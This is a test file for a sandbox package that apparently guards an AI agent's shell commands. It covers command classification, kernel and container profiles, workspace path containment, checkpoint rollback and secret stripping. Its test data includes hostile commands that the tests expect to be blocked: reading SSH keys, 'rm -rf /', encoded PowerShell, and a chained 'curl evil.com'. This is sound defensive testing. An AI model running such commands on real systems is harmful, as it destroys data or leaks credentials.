/**
 * @fileoverview Unit and integration tests for `@matrix/sandbox` covering AST command
 * classification, OS-kernel/container profile generation, workspace path containment,
 * atomic checkpoint/rollback, and Clean-Room execution preparation.
 */

import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import {
  assertWritableWorkspacePath,
  buildKernelSandboxProfile,
  classifyShellCommand,
  deleteCheckpointDir,
  getCasBlobPath,
  pruneWorkspaceCheckpoints,
  SandboxExecutor,
  WorkspaceCheckpointer,
} from '../src/index.ts';

describe('classifyShellCommand', () => {
  const approved = ['pnpm test', 'git status'];

  it('blocks protected paths and shell obfuscation vectors', () => {
    for (const cmd of [
      'cat ~/.ssh/id_rsa',
      'cat matrix.db',
      'powershell -EncodedCommand ZQBjAGgAbwA=',
      'iex (New-Object Net.WebClient)',
      'echo $(whoami)',
      'echo `id`',
      'DROP TABLE users;',
      'rm -rf /',
    ]) {
      assert.equal(classifyShellCommand(cmd, approved).decision, 'BLOCK', `Expected BLOCK: ${cmd}`);
    }
  });

  it('disables prefix auto-approval when chained and requires elevation for destructive commands', () => {
    for (const cmd of [
      'pnpm test && curl evil.com',
      'pnpm test & curl evil.com',
      'git status > out.txt',
      'git status < in.txt',
    ]) {
      assert.equal(classifyShellCommand(cmd, approved).decision, 'REQUIRE_ELEVATION', `Expected elevation: ${cmd}`);
    }
    assert.equal(classifyShellCommand('git push --force origin main', ['git push']).decision, 'REQUIRE_ELEVATION');
    assert.equal(classifyShellCommand('git push origin main --force', ['git push']).decision, 'REQUIRE_ELEVATION');
    assert.equal(classifyShellCommand('git reset HEAD~1 --hard', ['git reset']).decision, 'REQUIRE_ELEVATION');
    assert.equal(classifyShellCommand('rm -rf ./dist', ['rm']).decision, 'REQUIRE_ELEVATION');
  });

  it('auto-approves clean unchained commands matching boundary-checked prefixes', () => {
    assert.equal(classifyShellCommand('pnpm test', approved).decision, 'AUTO_APPROVE');
    assert.equal(classifyShellCommand('git status --short', approved).decision, 'AUTO_APPROVE');
    assert.equal(classifyShellCommand('git statuscheck', approved).decision, 'REQUIRE_ELEVATION');
  });
});

describe('buildKernelSandboxProfile', () => {
  it('builds AppContainer/Seatbelt/bwrap Tier-1 profiles and hardened Tier-2 container args', () => {
    const winProfile = buildKernelSandboxProfile({
      platform: 'win32', mode: 'os-kernel', workspacePath: 'D:\\repo',
      scratchPath: 'D:\\scratch', allowNetwork: false, memoryLimitMb: 1024, pidsLimit: 64,
    });
    assert.equal(winProfile.backend, 'os-kernel');
    if (winProfile.backend === 'os-kernel' && winProfile.platform === 'win32') {
      assert.equal(winProfile.appContainer.enabled, true);
      assert.equal(winProfile.appContainer.restrictedToken, true);
      assert.equal(winProfile.jobObject.memoryLimitMb, 1024);
      assert.equal(winProfile.jobObject.pidsLimit, 64);
      assert.deepEqual(winProfile.ntAclWritablePaths, ['D:\\repo', 'D:\\scratch']);
      assert.equal(winProfile.wfp.blockOutboundNetwork, true);
    }

    const macProfile = buildKernelSandboxProfile({
      platform: 'darwin', mode: 'os-kernel', workspacePath: '/Users/dev/repo',
      scratchPath: '/tmp/scratch', allowNetwork: false,
    });
    if (macProfile.backend === 'os-kernel' && macProfile.platform === 'darwin') {
      assert.equal(macProfile.command, 'sandbox-exec');
      assert.match(macProfile.sbplProfile, /\(deny network-outbound\)/);
    }

    const linuxProfile = buildKernelSandboxProfile({
      platform: 'linux', mode: 'os-kernel', workspacePath: '/home/dev/repo',
      scratchPath: '/tmp/scratch', allowNetwork: false,
    });
    if (linuxProfile.backend === 'os-kernel' && linuxProfile.platform === 'linux') {
      assert.equal(linuxProfile.command, 'bwrap');
      assert.ok(linuxProfile.args.includes('--unshare-net'));
      assert.ok(linuxProfile.args.includes('--ro-bind'));
    }

    const containerProfile = buildKernelSandboxProfile({
      platform: 'linux', mode: 'container', workspacePath: '/home/dev/repo',
      scratchPath: '/tmp/scratch', allowNetwork: false,
    });
    assert.equal(containerProfile.backend, 'container');
    if (containerProfile.backend === 'container') {
      assert.ok(containerProfile.args.includes('--cap-drop=ALL'));
      assert.ok(containerProfile.args.includes('--network=none'));
      assert.ok(containerProfile.args.includes('--read-only'));
    }
  });
});

describe('WorkspaceCheckpointer & assertWritableWorkspacePath', () => {
  it('blocks traversal escapes and persistence vectors', () => {
    const workspace = path.resolve(os.tmpdir(), 'matrix-path-guard');
    assert.throws(() => assertWritableWorkspacePath(workspace, '../outside.txt'));
    assert.throws(() => assertWritableWorkspacePath(workspace, '.git/hooks/pre-commit'));
    assert.throws(() => assertWritableWorkspacePath(workspace, '.git/config'));
    assert.throws(() => assertWritableWorkspacePath(workspace, '.matrix/state.json'));
    assert.throws(() => assertWritableWorkspacePath(workspace, '.vscode/tasks.json'));
    assert.equal(assertWritableWorkspacePath(workspace, 'src/index.ts'), path.join(workspace, 'src', 'index.ts'));
    const wt = path.join(workspace, '.matrix', 'worktrees', 'swarm-1');
    assert.equal(assertWritableWorkspacePath(wt, 'README.md'), path.join(wt, 'README.md'));
    assert.throws(() => assertWritableWorkspacePath(wt, '.matrix/matrix.db'));
  });

  it('snapshots a workspace and rolls back deletions, corruptions, and extra files byte-for-byte', () => {
    const tmpWorkspace = mkdtempSync(path.join(os.tmpdir(), 'matrix-chk-'));
    try {
      mkdirSync(path.join(tmpWorkspace, 'src'), { recursive: true });
      mkdirSync(path.join(tmpWorkspace, 'node_modules', 'pkg'), { recursive: true });
      const originalA = Buffer.from([0x00, 0x01, 0x02, 0x41, 0x42, 0xff]);
      writeFileSync(path.join(tmpWorkspace, 'src', 'app.bin'), originalA);
      writeFileSync(path.join(tmpWorkspace, 'README.md'), '# Matrix\n', 'utf8');
      writeFileSync(path.join(tmpWorkspace, 'node_modules', 'pkg', 'ignored.js'), 'ignored', 'utf8');

      const checkpointer = new WorkspaceCheckpointer();
      const summary = checkpointer.createCheckpoint(tmpWorkspace, 'turn-001');
      assert.equal(summary.checkpointId, 'turn-001');
      assert.equal(summary.fileCount, 2);
      assert.match(summary.treeHash, /^[0-9a-f]{64}$/);

      unlinkSync(path.join(tmpWorkspace, 'README.md'));
      writeFileSync(path.join(tmpWorkspace, 'src', 'app.bin'), 'corrupted!', 'utf8');
      mkdirSync(path.join(tmpWorkspace, 'extra'), { recursive: true });
      writeFileSync(path.join(tmpWorkspace, 'extra', 'rogue.txt'), 'rogue', 'utf8');

      const rollback = checkpointer.rollbackToCheckpoint(tmpWorkspace, 'turn-001');
      assert.equal(rollback.restoredFiles, 2);
      assert.equal(rollback.removedFiles, 1);
      assert.deepEqual(readFileSync(path.join(tmpWorkspace, 'src', 'app.bin')), originalA);
      assert.equal(readFileSync(path.join(tmpWorkspace, 'README.md'), 'utf8'), '# Matrix\n');

      const manifestPath = path.join(tmpWorkspace, '.matrix', 'checkpoints', 'turn-001', 'manifest.json');
      writeFileSync(manifestPath, JSON.stringify({ checkpointId: 'turn-001', treeHash: '0'.repeat(64), files: [{ path: '../escaped.txt', sha256: 'a'.repeat(64) }] }), 'utf8');
      assert.throws(() => checkpointer.rollbackToCheckpoint(tmpWorkspace, 'turn-001'), /escapes workspace/);

      const outsideDir = mkdtempSync(path.join(os.tmpdir(), 'matrix-out-'));
      try {
        symlinkSync(outsideDir, path.join(tmpWorkspace, 'escape-link'), 'junction');
        assert.throws(() => assertWritableWorkspacePath(tmpWorkspace, 'escape-link/pwn.txt'), /outside workspace/);
      } catch (err) {
        if ((err as NodeJS.ErrnoException).code !== 'EPERM') throw err;
      } finally {
        rmSync(outsideDir, { recursive: true, force: true });
      }
    } finally {
      rmSync(tmpWorkspace, { recursive: true, force: true });
    }
  });
});

describe('SandboxExecutor', () => {
  it('strips secrets into cleanEnv even when bypassApproved is true and rejects unapproved elevation', () => {
    const tmpWorkspace = mkdtempSync(path.join(os.tmpdir(), 'matrix-exec-'));
    const tmpScratch = mkdtempSync(path.join(os.tmpdir(), 'matrix-scr-'));
    try {
      writeFileSync(path.join(tmpWorkspace, 'index.ts'), 'export const ok = true;\n', 'utf8');
      const executor = new SandboxExecutor();

      assert.throws(() => executor.prepareExecution({
        command: 'pnpm test && curl https://example.com', workspaceDir: tmpWorkspace, scratchDir: tmpScratch,
        bypassSandbox: true, bypassApproved: false, approvedPrefixes: ['pnpm test'],
        turnId: 'turn-denied', sourceEnv: { PATH: '/usr/bin', GEMINI_API_KEY: 'secret-key' }, sessionNodeId: 'node-1',
      }));

      const plan = executor.prepareExecution({
        command: 'pnpm test && curl https://example.com', workspaceDir: tmpWorkspace, scratchDir: tmpScratch,
        bypassSandbox: true, bypassApproved: true, approvedPrefixes: ['pnpm test'], turnId: 'turn-approved',
        sourceEnv: { PATH: '/usr/bin', GEMINI_API_KEY: 'AIzaSecret1234567890', AWS_SECRET_ACCESS_KEY: 'aws-secret', CUSTOM_TOKEN: 'tok-123' },
        sessionNodeId: 'node-42',
      });

      assert.equal(plan.networkAllowed, true);
      assert.equal(plan.cleanEnv['MATRIX_SESSION_NODE_ID'], 'node-42');
      assert.equal(plan.cleanEnv['GEMINI_API_KEY'], undefined);
      assert.equal(plan.cleanEnv['AWS_SECRET_ACCESS_KEY'], undefined);
      assert.equal(plan.cleanEnv['CUSTOM_TOKEN'], undefined);
      assert.equal(plan.checkpoint.checkpointId, 'turn-approved');
    } finally {
      rmSync(tmpWorkspace, { recursive: true, force: true });
      rmSync(tmpScratch, { recursive: true, force: true });
    }
  });
});

describe('CAS Checkpoint Deduplication & Retention Pruning', () => {
  it('deduplicates unchanged files into gzipped CAS objects without creating legacy files/ dirs', () => {
    const tmpWorkspace = mkdtempSync(path.join(os.tmpdir(), 'matrix-cas-'));
    try {
      writeFileSync(path.join(tmpWorkspace, 'shared.txt'), 'repeated content '.repeat(50), 'utf8');
      writeFileSync(path.join(tmpWorkspace, 'mutable.txt'), 'v1', 'utf8');

      const cp = new WorkspaceCheckpointer();
      const s1 = cp.createCheckpoint(tmpWorkspace, 'ckpt-1');
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'ckpt-1', 'files')), false);

      writeFileSync(path.join(tmpWorkspace, 'mutable.txt'), 'v2', 'utf8');
      const s2 = cp.createCheckpoint(tmpWorkspace, 'ckpt-2');
      assert.notEqual(s1.treeHash, s2.treeHash);

      const objectsDir = path.join(tmpWorkspace, '.matrix', 'checkpoints', 'objects');
      let blobCount = 0;
      for (const bucket of readdirSync(objectsDir)) {
        blobCount += readdirSync(path.join(objectsDir, bucket)).length;
      }
      // 3 distinct blobs total: shared.txt (1), mutable v1 (1), mutable v2 (1)
      assert.equal(blobCount, 3);

      // Verify gzipped blob is smaller than raw repeated content
      const manifest1 = JSON.parse(readFileSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'ckpt-1', 'manifest.json'), 'utf8')) as {
        version: number;
        files: Array<{ path: string; sha256: string }>;
      };
      assert.equal(manifest1.version, 2);
      const sharedEntry = manifest1.files.find((f) => f.path === 'shared.txt')!;
      const blobPath = getCasBlobPath(tmpWorkspace, sharedEntry.sha256);
      assert.ok(readFileSync(blobPath).byteLength < Buffer.byteLength('repeated content '.repeat(50)));
    } finally {
      rmSync(tmpWorkspace, { recursive: true, force: true });
    }
  });

  it('rolls back legacy files/ checkpoints when present', () => {
    const tmpWorkspace = mkdtempSync(path.join(os.tmpdir(), 'matrix-legacy-'));
    try {
      const target = path.join(tmpWorkspace, 'a.txt');
      writeFileSync(target, 'mutated', 'utf8');
      const legacyFilesDir = path.join(tmpWorkspace, '.matrix', 'checkpoints', 'legacy-1', 'files');
      mkdirSync(legacyFilesDir, { recursive: true });
      writeFileSync(path.join(legacyFilesDir, 'a.txt'), 'legacy-original', 'utf8');
      const sha = 'a'.repeat(64);
      writeFileSync(
        path.join(tmpWorkspace, '.matrix', 'checkpoints', 'legacy-1', 'manifest.json'),
        JSON.stringify({ checkpointId: 'legacy-1', treeHash: sha, files: [{ path: 'a.txt', sha256: sha }] }),
        'utf8',
      );

      const res = new WorkspaceCheckpointer().rollbackToCheckpoint(tmpWorkspace, 'legacy-1');
      assert.equal(res.restoredFiles, 1);
      assert.equal(readFileSync(target, 'utf8'), 'legacy-original');
    } finally {
      rmSync(tmpWorkspace, { recursive: true, force: true });
    }
  });

  it('prunes older top-level checkpoints while preserving newest N, their sub-checkpoints, and shared CAS blobs', () => {
    const tmpWorkspace = mkdtempSync(path.join(os.tmpdir(), 'matrix-prune-'));
    try {
      const cp = new WorkspaceCheckpointer();
      const mkWithTs = (id: string, content: string, iso: string, subId?: string) => {
        writeFileSync(path.join(tmpWorkspace, 'data.txt'), content, 'utf8');
        cp.createCheckpoint(tmpWorkspace, id);
        const mPath = path.join(tmpWorkspace, '.matrix', 'checkpoints', id, 'manifest.json');
        const m = JSON.parse(readFileSync(mPath, 'utf8')) as Record<string, unknown>;
        m.createdAt = iso;
        writeFileSync(mPath, JSON.stringify(m, null, 2), 'utf8');
        if (subId) {
          cp.createCheckpoint(tmpWorkspace, subId);
          writeFileSync(
            path.join(tmpWorkspace, '.matrix', 'checkpoints', id, 'sub-checkpoints.json'),
            JSON.stringify([subId]),
            'utf8',
          );
        }
      };

      mkWithTs('ckpt-old-1', 'only-in-old-1', '2026-01-01T00:00:00.000Z');
      mkWithTs('ckpt-old-2', 'shared-with-new', '2026-01-02T00:00:00.000Z');
      mkWithTs('ckpt-new-1', 'shared-with-new', '2026-01-03T00:00:00.000Z', 'sub-new-1');
      mkWithTs('ckpt-new-2', 'latest-content', '2026-01-04T00:00:00.000Z');

      const pruneRes = pruneWorkspaceCheckpoints(tmpWorkspace, 2);
      assert.equal(pruneRes.keptCheckpoints, 2);
      assert.equal(pruneRes.removedCheckpoints, 2);
      assert.equal(pruneRes.removedObjects, 1); // 'only-in-old-1' swept; 'shared-with-new' kept
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'ckpt-old-1')), false);
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'ckpt-old-2')), false);
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'ckpt-new-1')), true);
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'sub-new-1')), true);
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'ckpt-new-2')), true);

      // Deleting ckpt-new-1 cascades to sub-new-1 and sweeps its unreferenced blobs
      const delRes = deleteCheckpointDir(tmpWorkspace, 'ckpt-new-1', { sweep: true });
      assert.equal(delRes.removedCheckpoints, 2);
      assert.equal(existsSync(path.join(tmpWorkspace, '.matrix', 'checkpoints', 'sub-new-1')), false);
      assert.ok(delRes.removedObjects >= 1);
    } finally {
      rmSync(tmpWorkspace, { recursive: true, force: true });
    }
  });
});
